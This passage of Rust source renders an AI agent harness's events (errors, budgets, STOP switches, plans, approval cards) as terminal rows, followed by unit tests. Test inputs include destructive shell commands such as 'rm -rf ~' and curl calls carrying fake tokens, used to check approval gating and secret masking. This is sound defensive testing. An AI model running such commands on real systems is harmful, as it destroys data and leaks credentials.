        // The answer to `/model X` on the signed channel (chela#471): a switch has its row above.
        "model_switch_result" => {
            if live.input_events {
                if let Some(seq) = frame_number(&v["id"]) {
                    live.input_facts.push(InputFact::ModelDone(seq));
                }
            }
            live.settle();
            match str_of(&v, "code") {
                code if code == "switched" => vec![],
                code => vec![vec![s(format!("  model not switched: {code}"), dim())]],
            }
        }
        // The row of the `skill` call that loaded it already names it: not drawn twice.
        "skill_loaded" => match row_of(&v, "name") {
            name if live.called_skill.as_ref() == Some(&name) => {
                live.called_skill = None;
                vec![]
            }
            name => vec![vec![
                s(format!("{} skill ", glyph("●", "*")), own(dim())),
                s(name, dim()),
            ]],
        },
        "task_end" => {
            let added = close_marks_partial(live, &v, "cost_usd", live.task_counted);
            let process = live.process_counted;
            live.process_counted = (process.0 + added.0, process.1 + added.1);
            live.task_counted = (0.0, 0);
            let turns = v.get("turns").and_then(Value::as_u64).unwrap_or(0);
            let cost = cost_label(v.get("cost_usd").and_then(Value::as_f64), usage_partial(&v));
            let dur = v
                .get("duration_secs")
                .and_then(Value::as_f64)
                .unwrap_or(0.0);
            // `TaskEnd.exit_reason` (when present) is the authoritative outcome;
            // only when it's absent do we fall back to the last `turn_end.stop_reason`
            // seen in this task. AC-649-P's text also names an "ACs" field with no
            // equivalent anywhere on the wire — omitted rather than fabricated (see
            // PR body).
            let exit_reason = v.get("exit_reason").and_then(Value::as_str);
            let bucket = match exit_reason.unwrap_or(live.last_stop_reason.as_str()) {
                "done" | "assistant_stopped" | "delegation_callback_sent" => "done",
                "context_exhausted" => "context_exhausted",
                _ => "done_failure",
            };
            vec![vec![
                s(
                    format!("══ task {bucket} "),
                    own(fg(Color::Cyan).add_modifier(Modifier::BOLD)),
                ),
                s(
                    format!(
                        "· {turns} turns · {} tools · {dur:.1}s · {cost}",
                        live.task_tools
                    ),
                    dim(),
                ),
            ]]
        }
        "error" => {
            // chela#1000: only an explicit `fatal:false` is a warning; a missing or
            // malformed `fatal` keeps the failure rendering.
            let (mark, colour) = if v.get("fatal").and_then(Value::as_bool) == Some(false) {
                (glyph("⚠", "!"), Color::Yellow)
            } else {
                (glyph("✗", "X"), Color::Red)
            };
            live.last_error_code = str_of(&v, "code");
            let (code, text) = (live.last_error_code.clone(), str_of(&v, "message"));
            if matches!(
                code.as_str(),
                "unknown_skill" | "skill_unreadable" | "retry_failed"
            ) || live.input_events && code == "attachment_refused"
            {
                live.input_turn = false;
                live.settle(); // that prompt starts no turn
            }
            if code == "retry_failed" {
                live.input_facts.push(InputFact::NoTurn("/retry"));
            }
            // A sandbox that started can still turn bash off if files are not protected.
            live.sandbox_off &= code != "sandbox_confinement_downgraded";
            live.sandbox_failed |= code == "sandbox_unavailable"
                || (code == "bash_unavailable"
                    && (live.sandbox_off || text.contains("Could not start the sandbox")));
            vec![vec![s(
                format!("{mark} {code} · {text}"),
                fg(colour),
            )]]
        }
        "process_end" => {
            live.ended = true;
            close_marks_partial(live, &v, "total_cost_usd", live.process_counted);
            (live.task_counted, live.process_counted) = ((0.0, 0), (0.0, 0));
            live.exit_code = v["exit_code"].as_i64();
            (live.busy, live.turn_open, live.input_turn) = (false, false, false);
            live.compacts.clear();
            live.proposals.clear();
            live.promoted_steers.clear();
            live.stop_tools();
            live.batches.retain(|batch| batch != ASKED); // it answered every command it ran
            vec![vec![s(
                format!("process end · exit {}", str_of(&v, "exit_code")),
                dim(),
            )]]
        }
        "input_rejected" => {
            let count = v.get("count").and_then(Value::as_u64).unwrap_or(0);
            let bytes = v.get("bytes").and_then(Value::as_u64).unwrap_or(0);
            let since_seq = v.get("since_seq").and_then(Value::as_u64).unwrap_or(0);
            vec![vec![s(
                format!(
                    "{} input rejected · {count} line(s), {bytes} byte(s) dropped since seq {since_seq}",
                    glyph("■", "#")
                ),
                own(fg(Color::Red)),
            )]]
        }
        "attach_rejected" => {
            let count = v.get("count").and_then(Value::as_u64).unwrap_or(0);
            let epoch = v.get("epoch").and_then(Value::as_u64).unwrap_or(0);
            vec![vec![
                s(format!("{} ", glyph("■", "#")), own(fg(Color::Red))),
                s(
                    format!(
                        "reattach rejected · {} ({count}x, epoch {epoch})",
                        str_of(&v, "reason")
                    ),
                    fg(Color::Red),
                ),
            ]]
        }
        "policy_override" => {
            let (tool, by) = (short(&v, "tool_name"), short(&v, "override_source"));
            let rule = short(&v, "original_policy_id");
            let why = short(&v, "override_reason");
            let rest = format!("{tool} · {rule} refused it, {by} allowed it: {why}");
            notice(glyph("⚠", "!"), Color::Yellow, "policy override", rest)
        }
        "turn_retry" => {
            let (n, max) = (short(&v, "attempt"), short(&v, "max"));
            let wait = sane(&v, "backoff_secs").map_or(String::new(), |d| format!(" in {d:.1}s"));
            let rest = format!("attempt {n}/{max}{wait} · {}", short(&v, "reason"));
            notice(glyph("▲", "!"), Color::Yellow, "retrying", rest)
        }
        "phase_change" => {
            let (step, total) = (sane(&v, "step"), sane(&v, "total"));
            let at = step.zip(total).map(|(n, of)| format!("step {n}/{of}"));
            let label = Some(short(&v, "label")).filter(|l| !l.is_empty());
            let detail: Vec<String> = at.into_iter().chain(label).collect();
            let mut rest = short(&v, "to");
            if !detail.is_empty() {
                rest.push_str(&format!(" ({})", detail.join(": ")));
            }
            notice(glyph("◇", "*"), Color::Cyan, "phase", rest)
        }
        "plan" => {
            let row = plan_line(&v).filter(|row| {
                *row != live.plan_row && (row != "cleared" || !live.plan_row.is_empty())
            });
            live.plan_drawn = row.is_some();
            row.map_or(vec![], |row| {
                live.plan_row.clone_from(&row);
                notice(glyph("◇", "*"), Color::Cyan, "plan", row)
            })
        }
        "plan_progress" => match (short(&v, "step_id"), short(&v, "status")) {
            (step, status) if step.is_empty() => {
                notice(glyph("◇", "*"), Color::Cyan, "plan ended", status)
            }
            // The snapshot that came with this one drew it. A failure always says which step.
            (_, status)
                if prev_kind == "plan_step_status" && live.plan_drawn && status != "failed" =>
            {
                vec![]
            }
            (step, status) => {
                let rest = format!("{step} {status}");
                notice(glyph("◇", "*"), Color::Cyan, "plan step", rest)
            }
        },
        "goal_done" => {
            let rest = match v["diff_lines"].as_u64() {
                Some(n) => format!("{n} lines changed"),
                None => "size of the change unknown".to_string(),
            };
            notice(glyph("✓", "OK"), Color::Green, "goal done", rest)
        }
        "goal_wake_held" => {
            let why = short(&v, "reason");
            notice(glyph("▲", "!"), Color::Yellow, "wakes held", why)
        }
        "killed_by_switch" => {
            let hard = v["hard"] != false;
            let rest = match short(&v, "path") {
                path if path.is_empty() && hard => {
                    "still in force: wakes held; /proactive resume releases it".to_string()
                }
                path if hard => format!(
                    "{path} · wakes held, running agents cancelled; remove or change it first, then /proactive resume"
                ),
                path => format!("{path} · wakes held; remove the file to end the STOP"),
            };
            let label = if hard { "hard STOP" } else { "STOP" };
            notice(glyph("■", "#"), Color::Red, label, rest)
        }
        "budget_exhausted" => {
            let why = short(&v, "reason");
            let rest = format!("no new wakes or agents this session · {why}");
            notice(glyph("■", "#"), Color::Red, "budget exhausted", rest)
        }
        "budget_raised" => {
            let limit = |side: &str, key: &str| {
                let said = Some(short(&v[side], key)).filter(|n| !n.is_empty());
                said.unwrap_or_else(|| "no limit".to_string())
            };
            let names = ["wakes", "spawns", "forks", "usd", "tokens"].into_iter();
            let changed = names.filter_map(|name| {
                let key = format!("max_{name}");
                let (from, to) = (limit("from", &key), limit("to", &key));
                (from != to).then(|| format!("{name} {from} {} {to}", glyph("→", "->")))
            });
            let rest = changed.collect::<Vec<_>>().join(", ");
            notice(glyph("▲", "!"), Color::Yellow, "budget raised", rest)
        }
        "budget_unsaved" => {
            let tail = if v["pending"] == false {
                "spend written again since"
            } else {
                "a resume may undercount the spend"
            };
            let rest = format!("{tail} · {}", short(&v, "reason"));
            notice(glyph("▲", "!"), Color::Yellow, "budget not saved", rest)
        }
        // #609: the answers to a `!command` and a file read of the person.
        "user_shell_result" | "read_file_result" => {
            let shell = kind == "user_shell_result";
            let read = format!("read {}", short(&v, "path"));
            let (what, refused, body, why) = match shell {
                true => ("shell", "blocked", "output", "output"),
                false => (read.as_str(), "refused", "content", "reason"),
            };
            let is_refused = !v[refused].is_null();
            let bad = is_refused || (shell && v["exit_code"] != 0);
            let style = if bad { fg(Color::Red) } else { dim() };
            let shown_style = if is_refused { notice_style(style) } else { style };
            let rest = if !is_refused {
                let lines: Vec<String> = str_of(&v, body).lines().map(bound).collect();
                let more = keep_output(live, &lines, 0, style);
                let first = lines.iter().find(|l| !l.trim().is_empty());
                let first = first.map_or_else(
                    || match (shell, lines.is_empty()) {
                        (true, _) => "(no output)",
                        (_, true) => "(empty)",
                        _ => "(blank)",
                    },
                    String::as_str,
                );
                let cut = ["", " · cut"][usize::from(v["truncated"] == true)];
                // Null: chela does not say why there is no code.
                let code = match short(&v, "exit_code").as_str() {
                    code if !shell || code == "0" => String::new(),
                    "" => " · no exit code (killed, timed out, did not run or unknown)".to_string(),
                    code => format!(" · exit code {code}"),
                };
                format!("{first}{more}{cut}{code}")
            } else {
                let by = match short(&v, refused) {
                    rule if rule.is_empty() => rule,
                    rule => format!(" by {rule}"),
                };
                format!("{refused}{by}: {}", short(&v, why))
            };
            vec![vec![s(
                format!("  {}  {what} · {rest}", glyph("⎿", "L")),
                shown_style,
            )]]
        }
        other => vec![vec![s(format!("[{}]", first_line(other)), dim())]],
    }
}

/// chela#471: a proposed plan waits for the person as an approval does, so it is read as one: its
/// action is the steps, one a line. A step that is not text makes it malformed (deny only).
fn plan_request(v: Value) -> Value {
    if v["type"] != "plan_proposed" {
        return v;
    }
    let steps = v["steps"].as_array().map_or(&[][..], Vec::as_slice);
    let row = |s: &Value| Some(format!("{}: {}", s["id"].as_str()?, s["title"].as_str()?));
    let rows: Option<Vec<_>> = steps.iter().map(row).collect();
    let action = rows.filter(|rows| !rows.is_empty()).map(|r| r.join("\n"));
    let ids: Vec<_> = steps.iter().map(|step| &step["id"]).collect();
    json!({"type": "approval_request", "id": v["plan_id"], "action_hash": v["plan_hash"],
        "tool": "plan", "tier": "plan", "rule": "propose_plan", "action": action, "plan": ids,
        "reason": "chela waits: y accepts every step, n or d rejects the plan"})
}

/// chela#471: chela did not take the answer. Its card comes back to be answered again, unless
/// the request or process is closed, or another card is on screen.
fn answer_refused(live: &mut Live, card: PendingApproval, reason: &str) -> Logical {
    let tool = crate::thai_words::field_display(&card.tool);
    let what = if live.ended || reason == "unknown_request" {
        "that request is closed".to_string()
    } else if live.pending_approval.is_some() {
        format!("{reason}; another request is on screen")
    } else {
        live.pending_approval = Some(card);
        format!("{reason}; it still waits for an answer")
    };
    let dot = glyph("·", "-");
    vec![s(format!("{dot} {tool} answer not taken: {what}"), dim())]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn duplicate_skipped_shows_the_prompt_not_sent_row() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"turn_end","stop_reason":"duplicate_skipped"}"#,
            &mut live,
        );
        let text = plain(&out);
        assert_eq!(text, format!("  ↳ {}", DUPLICATE_NOTICE));
        assert!(text.contains("same text was sent in the last 5 minutes"));
        assert!(text.contains("change it"));
        // Tagged as a notice so the transcript wraps it by word.
        assert!(out[0][0].style.sub_modifier.contains(Modifier::UNDERLINED));
        live.skip_duplicate_notice = true;
        let out = line(
            r#"{"type":"turn_end","stop_reason":"duplicate_skipped"}"#,
            &mut live,
        );
        assert!(out.is_empty(), "agent mail skip shows no row");
    }

    #[test]
    fn bound_to_keeps_thai_clusters_whole() {
        let text = format!("{}น้ำnext", "x".repeat(198));
        assert_eq!(bound_to(&text, 200), format!("{}…", "x".repeat(198)));
    }

    fn line(json: &str, live: &mut Live) -> Vec<Logical> {
        apply(json, live, 200)
    }

    fn plain(rows: &[Logical]) -> String {
        rows.iter()
            .flat_map(|r| r.iter().map(|sp| sp.content.as_ref()))
            .collect::<Vec<_>>()
            .join("")
    }

    /// Only chela's answer to an `/orchestrate --batch …` takes one unanswered entry away.
    #[test]
    fn an_unanswered_orchestrate_ends_with_its_own_answer() {
        for (said, left) in [
            (
                "[orchestrate] started batch b2 (pid 78): 1 task; log /l; x",
                1,
            ),
            ("[orchestrate] cannot read c.json: no such file", 1),
            (
                "[orchestrate] batch b1 is already running in this session (pid 77)",
                1,
            ),
            ("[orchestrate] batch b1 exited 0 (pid 77) - done", 2),
            (
                "[orchestrate] batch b1 (pid 77) is still running; stop it",
                2,
            ),
            (
                "[orchestrate] batch b1 state unknown (gone) (pid 77) - done",
                2,
            ),
            (
                "[orchestrate] batch b1 is already stopping; none was sent",
                2,
            ),
            ("[orchestrate] sent SIGTERM to batch b1 (pid 77)", 2),
            ("[orchestrate] could not signal batch b1", 2),
            (
                "[orchestrate] no running batch b9 was started by this session",
                2,
            ),
            ("[orchestrate] no batch was started by this session", 2),
            ("[orchestrate] b1 pid 77 running; log /l", 2),
            ("[orchestrate] status b9: no such batch", 2),
            ("[orchestrate] usage: /orchestrate --batch FILE", 2),
            ("batch b1: 1 of 2 tasks done", 2),
        ] {
            let mut live = Live {
                batches: [ASKED, "b1 (pid 77)", ASKED].map(String::from).into(),
                ..Live::default()
            };
            live.batch_line(said);
            let asked = |live: &Live| live.batches.iter().filter(|b| *b == ASKED).count();
            assert_eq!(asked(&live), left, "{said}");
            line(r#"{"type":"process_end","exit_code":0}"#, &mut live);
            assert_eq!(asked(&live), 0, "{said}");
        }
    }

    #[test]
    fn late_events_cannot_open_work_or_approval() {
        for event in [
            r#"{"type":"turn_start"}"#,
            r#"{"type":"task_start","wake_source":"timer"}"#,
            r#"{"type":"input_received","input_seq":1,"disposition":"steer_as_prompt","waiting":1}"#,
            r#"{"type":"approval_request","id":"late"}"#,
            r#"{"type":"plan_proposed","plan_id":"late","steps":[{"id":"a","title":"do it"}]}"#,
            r#"{"type":"input_ack","input_id":"t2","status":"rejected","reason":"not_delivered"}"#,
        ] {
            let mut live = Live::default();
            live.steers
                .push_back((1, "t1".into(), "queued steer".into()));
            line(r#"{"type":"approval_request","id":"answered"}"#, &mut live);
            live.answered = Some(("t2".into(), live.pending_approval.take().unwrap()));
            line(r#"{"type":"process_end"}"#, &mut live);
            line(event, &mut live);
            assert!(!live.busy && !live.turn_open, "{event}");
            assert!(live.pending_approval.is_none(), "{event}");
            assert!(live.process_ended(), "{event}");
        }
    }

    /// A replayed file can hold two recordings: the second one shows its own model and turn.
    #[test]
    fn a_second_recording_starts_after_the_first_one_ended() {
        let mut live = Live::default();
        for event in [
            r#"{"type":"process_start","model":"first"}"#,
            r#"{"type":"turn_start"}"#,
            r#"{"type":"process_end"}"#,
        ] {
            line(event, &mut live);
        }
        assert!(live.process_ended() && !live.busy);
        let rows = line(r#"{"type":"process_start","model":"second"}"#, &mut live);
        assert!(plain(&rows).contains("second"), "{}", plain(&rows));
        line(r#"{"type":"turn_start"}"#, &mut live);
        assert!(!live.process_ended() && live.busy && live.turn_open);
    }

    #[test]
    fn compact_reads_before_after_tokens_and_shows_percentage() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"compact","before_tokens":10000,"after_tokens":4000}"#,
            &mut live,
        );
        let text = plain(&out);
        assert!(text.contains("10000"), "{text}");
        assert!(text.contains("4000"), "{text}");
        assert!(text.contains("60%"), "{text}");
    }

    #[test]
    fn session_note_renders_dim_notice_with_kind_path_errno() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"session_note","kind":"identity_record_failed","path":"/tmp/x","errno":13}"#,
            &mut live,
        );
        let text = plain(&out);
        assert!(text.contains("identity_record_failed"));
        assert!(text.contains("/tmp/x"));
        assert!(text.contains("13"));
    }

    #[test]
    fn policy_block_after_session_note_same_turn_links_to_kernel_log() {
        let mut live = Live::default();
        line(
            r#"{"type":"session_note","kind":"identity_record_failed","path":"/tmp/x","errno":13}"#,
            &mut live,
        );
        let out = line(
            r#"{"type":"policy_block","policy_id":"headless","reason":"unreadable"}"#,
            &mut live,
        );
        assert!(plain(&out).contains("see kernel.log"));
    }

    #[test]
    fn policy_block_without_a_preceding_session_note_has_no_kernel_log_hint() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"policy_block","policy_id":"headless","reason":"unreadable"}"#,
            &mut live,
        );
        assert!(!plain(&out).contains("see kernel.log"));
    }

    #[test]
    fn policy_block_never_claims_a_tier_field_that_does_not_exist() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"policy_block","policy_id":"headless","reason":"unreadable"}"#,
            &mut live,
        );
        assert!(!plain(&out).to_lowercase().contains("tier"));
    }

    #[test]
    fn input_ack_renders_only_when_rejected() {
        let mut live = Live::default();
        let accepted = line(
            r#"{"type":"input_ack","input_id":"i1","status":"accepted"}"#,
            &mut live,
        );
        assert!(accepted.is_empty());
        let rejected = line(
            r#"{"type":"input_ack","input_id":"i2","status":"rejected","reason":"unknown_request"}"#,
            &mut live,
        );
        assert!(plain(&rejected).contains("unknown_request"));
    }

    #[test]
    fn attach_changed_and_interrupt_pending_render_a_notice() {
        let mut live = Live::default();
        let a = line(
            r#"{"type":"attach_changed","epoch":2,"nonce_c":"n"}"#,
            &mut live,
        );
        assert!(plain(&a).contains("epoch 2"));
        let b = line(r#"{"type":"interrupt_pending","tool":"bash"}"#, &mut live);
        assert!(plain(&b).contains("bash"));
    }

    #[test]
    fn policy_evaluated_is_silent_even_though_it_fires_every_tool_call() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"policy_evaluated","tool_name":"bash","verdict":"allow","policy_id":"policy-chain"}"#,
            &mut live,
        );
        assert!(out.is_empty());
    }

    #[test]
    fn approval_request_sets_pending_and_writes_the_action_to_the_transcript() {
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"bash: {\"command\":\"rm -rf /tmp/x\"}","action_hash":"h","tier":"require_approval","rule":"destructive","reason":"wide delete"}"#,
            &mut live,
        );
        assert_eq!(out.len(), 2, "header + one action line");
        assert!(plain(&out).contains("rm -rf /tmp/x"));
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.request_id, "r1");
        assert_eq!(appr.tool, "bash");
        assert!(appr.editable);
    }

    /// #977: a multi-line tool input shows its first line and counts the rest.
    #[test]
    fn tool_summary_counts_the_lines_it_does_not_show() {
        let _guard = display_test_lock();
        let one = serde_json::json!({"command": "ls"});
        assert_eq!(tool_summary("bash", &one), "ls");
        let three = serde_json::json!({"command": "ls\nrm -rf ~\r\necho"});
        assert_eq!(tool_summary("bash", &three), "ls … +2 more lines");
        let two = serde_json::json!({"command": "ls\nrm -rf ~"});
        assert_eq!(tool_summary("bash", &two), "ls … +1 more line");
        let trailing = serde_json::json!({"command": "ls\n"});
        assert_eq!(tool_summary("bash", &trailing), "ls");
    }

    /// #981, #984, chela#471: the pending action is the raw wire action (what y/a approve). An
    /// edit starts from its `command` alone, and only when the box can hold that text as it is.
    #[test]
    fn an_edit_starts_from_the_command_in_the_action_chela_builds() {
        let _guard = display_test_lock();
        let card = |tool: &str, input: Value| {
            let mut live = Live::default();
            let action = chela_policy::normalised_action(tool, &input);
            let event = json!({"type": "approval_request", "id": "r1", "tool": tool,
                "action": action, "action_hash": "h", "tier": "t", "rule": "r", "reason": "x"});
            line(&event.to_string(), &mut live);
            let card = live.pending_approval.expect("pending");
            assert_eq!(card.action, action, "raw action kept");
            card
        };
        for command in [
            "ls -l",
            "echo \"a\\n\" > 'b c'",
            "one\ntwo\n",
            "echo สวัสดี",
            "x: {}",
        ] {
            for tool in ["bash", "monitor_start"] {
                // chela keeps the other fields of the input, so they do not stop an edit.
                let card = card(tool, json!({"command": command, "timeout": 5}));
                assert!(card.editable, "{command:?}");
                assert_eq!(card.edit_seed, command);
            }
        }
        for input in [
            json!({"command": "a\tb"}),
            json!({"command": "a\rb"}),
            json!({"command": "a\u{1b}[2Jb"}),
            json!({"command": "a\u{2028}b"}),
            // Enter would be refused for these, also with nothing changed.
            json!({"command": "echo caf\u{e9}"}),
            json!({"command": "echo \u{1F600}"}),
            json!({"command": "echo ok\nls \u{202E}txt"}),
            json!({"command": "curl -H [REDACTED:github-token] u"}),
            json!({"command": "curl [REDACTED] u"}),
            json!({"command": 7}),
            json!({"path": "x"}),
        ] {
            let card = card("bash", input);
            assert!(
                !card.editable && card.edit_seed.is_empty(),
                "{}",
                card.action
            );
        }
        assert!(!card("write_file", json!({"command": "ls"})).editable);
    }

    /// #1006 R1: `tool`, `tier`, `rule` and `reason` are kept as sent. A tool that
    /// only reads `bash` once its ESC is stripped is not editable, and the
    /// transcript names the ESC instead of hiding it.
    #[test]
    fn approval_request_keeps_tool_and_card_fields_raw() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"ba\u001bsh","action":"ls","action_hash":"h","tier":"t\tx","rule":"r\u000b1","reason":"a\nb"}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.tool, "ba\u{1b}sh");
        assert!(
            !appr.editable,
            "only the exact wire name `bash` is editable"
        );
        assert_eq!(appr.tier, "t\tx");
        assert_eq!(appr.rule, "r\u{b}1");
        assert_eq!(appr.reason, "a\nb");
        assert!(appr.malformed.is_empty());
        let header = plain(&out);
        assert!(header.contains("ba⟨U+001B⟩sh · 1 line"), "{header}");
        assert!(!header.contains('\u{1b}'), "{header}");
    }

    /// chela#1075 B21 3a/3b: a producer's masked copy is what the transcript and card show,
    /// with `[N parts hidden]`; the raw action, the hash and the edit seed stay as sent. An
    /// old frame with no display fields is light-scrubbed instead, and a clean one is
    /// unchanged with no marker.
    #[test]
    fn approval_request_shows_the_masked_copy_and_keeps_the_raw_action_and_hash() {
        let _guard = display_test_lock();
        let fake = format!("ghp_{}", "F".repeat(36));
        let raw = format!("curl -H Authorization: Bearer {fake} x");
        // New producer: display fields + count.
        let mut live = Live::default();
        let out = line(
            &format!(
                r#"{{"type":"approval_request","id":"r1","tool":"bash","action":"{raw}","action_hash":"h1","tier":"t","rule":"r","reason":"saw {fake}","action_display":"curl -H Authorization: [REDACTED:auth-header] x","reason_display":"saw [REDACTED:github-token]","hidden_parts":2}}"#
            ),
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.action, raw, "raw action kept");
        assert_eq!(appr.shown_reason(), "saw [REDACTED:github-token]");
        assert_eq!(appr.hidden_parts, 2);
        let text = plain(&out);
        assert!(!text.contains(&fake), "{text}");
        assert!(text.contains("[REDACTED:auth-header]"), "{text}");
        assert!(text.contains("[2 parts hidden]"), "{text}");
        let answer: Value = appr.answer_json("allow", None);
        assert_eq!(answer["action_hash"], "h1");

        // Old producer: no display fields, the raw text carries the secret.
        let mut live = Live::default();
        let out = line(
            &format!(
                r#"{{"type":"approval_request","id":"r1","tool":"bash","action":"{raw}","action_hash":"h1","tier":"t","rule":"r","reason":"x"}}"#
            ),
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.action, raw, "raw action kept");
        assert!(
            !appr.shown_action().contains(&fake),
            "{}",
            appr.shown_action()
        );
        assert_eq!(appr.hidden_parts, 1);
        let text = plain(&out);
        assert!(
            !text.contains(&fake) && text.contains("[1 part hidden]"),
            "{text}"
        );

        // Clean frame: no display copy, no marker.
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"ls -l","action_hash":"h","tier":"t","rule":"r","reason":"x"}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert!(appr.display_action.is_none() && appr.hidden_parts == 0);
        assert!(!plain(&out).contains("hidden"), "{}", plain(&out));
    }

    /// B21 round 1: the hidden count is the producer's plus what the light scrub masks
    /// additionally (a secret only the TUI scrub knows, here in the reason).
    #[test]
    fn hidden_count_adds_the_producers_and_the_extra_light_scrub_parts() {
        let _guard = display_test_lock();
        let fake = format!("ghp_{}", "F".repeat(36));
        let mut live = Live::default();
        let out = line(
            &format!(
                r#"{{"type":"approval_request","id":"r1","tool":"bash","action":"curl -H Authorization:Zq8Zq8Zq8Zq8 x","action_hash":"h","tier":"t","rule":"r","reason":"saw {fake}","action_display":"curl -H Authorization:[REDACTED:auth-header] x","hidden_parts":1}}"#
            ),
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.hidden_parts, 2);
        assert!(!appr.shown_reason().contains(&fake));
        assert!(plain(&out).contains("[2 parts hidden]"), "{}", plain(&out));
        // A producer count with no display copy shows no note.
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"ls","action_hash":"h","tier":"t","rule":"r","reason":"x","hidden_parts":3}"#,
            &mut live,
        );
        assert!(!plain(&out).contains("hidden"), "{}", plain(&out));
    }

    /// chela#1148 §1: a shown copy that differs from the raw text but holds no complete
    /// marker still hides at least one part, so it counts 1, not 0.
    #[test]
    fn hidden_count_floors_a_copy_without_a_complete_marker() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"curl SECRETVALUE x","action_hash":"h","tier":"t","rule":"r","reason":"x","action_display":"curl [REDACTED] x"}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.hidden_parts, 1);
        assert!(plain(&out).contains("[1 part hidden]"), "{}", plain(&out));
        // `a.b` is not a marker label (no `.`), so the reason copy has no complete marker
        // either: 1 + 1.
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"curl SECRETVALUE x","action_hash":"h","tier":"t","rule":"r","reason":"saw x","action_display":"curl [REDACTED] x","reason_display":"saw [REDACTED:a.b]"}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.hidden_parts, 2);
        assert!(plain(&out).contains("[2 parts hidden]"), "{}", plain(&out));
    }

    /// chela#1091 E9: the note counts the markers in the shown copies (floor 1 per copy,
    /// chela#1148); the producer's own
    /// `hidden_parts` is not added on top.
    #[test]
    fn hidden_count_is_the_markers_shown_not_the_producers_field() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"a AAAA b BBBB c","action_hash":"h","tier":"t","rule":"r","reason":"x","action_display":"a [REDACTED:t] b [REDACTED:t] c","hidden_parts":5}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.hidden_parts, 2);
        assert!(plain(&out).contains("[2 parts hidden]"), "{}", plain(&out));
    }

    /// B21 3b: other producer text (a message) passes through the light scrub.
    #[test]
    fn producer_text_is_light_scrubbed() {
        let _guard = display_test_lock();
        let fake = format!("ghp_{}", "F".repeat(36));
        let mut live = Live::default();
        let out = line(
            &format!(r#"{{"type":"error","code":"x","fatal":false,"message":"bad {fake} here"}}"#),
            &mut live,
        );
        assert!(!plain(&out).contains(&fake), "{}", plain(&out));
        let out = line(&format!("not json {fake}"), &mut live);
        assert!(!plain(&out).contains(&fake), "{}", plain(&out));
    }

    /// #987 R2 L2: `id` and `action_hash` are echoed in the answer, so they are kept
    /// as sent: VT, FF and NEL are not turned into line breaks there, and the card's
    /// identity (`approval_key`) compares the same raw values.
    #[test]
    fn approval_request_id_and_hash_reach_the_answer_byte_for_byte() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        line(
            r#"{"type":"approval_request","id":"r\u000b1\u0085","tool":"bash","action":"ls","action_hash":"h\u000ch\r\t","tier":"t","rule":"r","reason":"x"}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.request_id, "r\u{b}1\u{85}");
        assert_eq!(appr.action_hash, "h\u{c}h\r\t");
        let v: Value = appr.answer_json("allow", None);
        assert_eq!(v["request_id"], "r\u{b}1\u{85}");
        assert_eq!(v["action_hash"], "h\u{c}h\r\t");
    }

    /// #976: a frame with a field missing, not a string, or an empty id is marked
    /// malformed and says so in the transcript; a whole frame is not.
    #[test]
    fn malformed_approval_request_names_its_bad_fields() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let out = line(
            r#"{"type":"approval_request","id":"","tool":"bash","action":"ls","tier":"t","rule":7,"reason":"x"}"#,
            &mut live,
        );
        let appr = live.pending_approval.as_ref().expect("pending");
        assert_eq!(appr.malformed, vec!["id", "action_hash", "rule"]);
        assert!(
            plain(&out).contains("malformed approval_request (bad: id, action_hash, rule)"),
            "{}",
            plain(&out)
        );
        let mut live = Live::default();
        line(
            r#"{"type":"approval_request","id":"r1","tool":"bash","action":"","action_hash":"h","tier":"","rule":"","reason":""}"#,
            &mut live,
        );
        assert!(live.pending_approval.expect("pending").malformed.is_empty());
        // Each field on its own: missing, then not a string.
        let whole = serde_json::json!({"type":"approval_request","id":"r1","tool":"bash","action":"ls","action_hash":"h","tier":"t","rule":"r","reason":"x"});
        for key in [
            "id",
            "tool",
            "action",
            "action_hash",
            "tier",
            "rule",
            "reason",
        ] {
            for bad in [None, Some(serde_json::json!(7))] {
                let mut frame = whole.clone();
                match &bad {
                    None => frame.as_object_mut().unwrap().remove(key),
                    Some(v) => frame.as_object_mut().unwrap().insert(key.into(), v.clone()),
                };
                let mut live = Live::default();
                line(&frame.to_string(), &mut live);
                let appr = live.pending_approval.expect("pending");
                assert_eq!(appr.malformed, vec![key], "{key} {bad:?}");
            }
        }
        let mut live = Live::default();
        line(
            r#"{"type":"approval_request","id":"r1","tool":"","action":"ls","action_hash":"h","tier":"t","rule":"r","reason":"x"}"#,
            &mut live,
        );
        assert_eq!(
            live.pending_approval.expect("pending").malformed,
            vec!["tool"]
        );
    }

    /// #969: a lone sara am opening an action is escaped in the transcript too.
    #[test]
    fn transcript_escapes_a_lone_sara_am() {
        let _guard = display_test_lock();
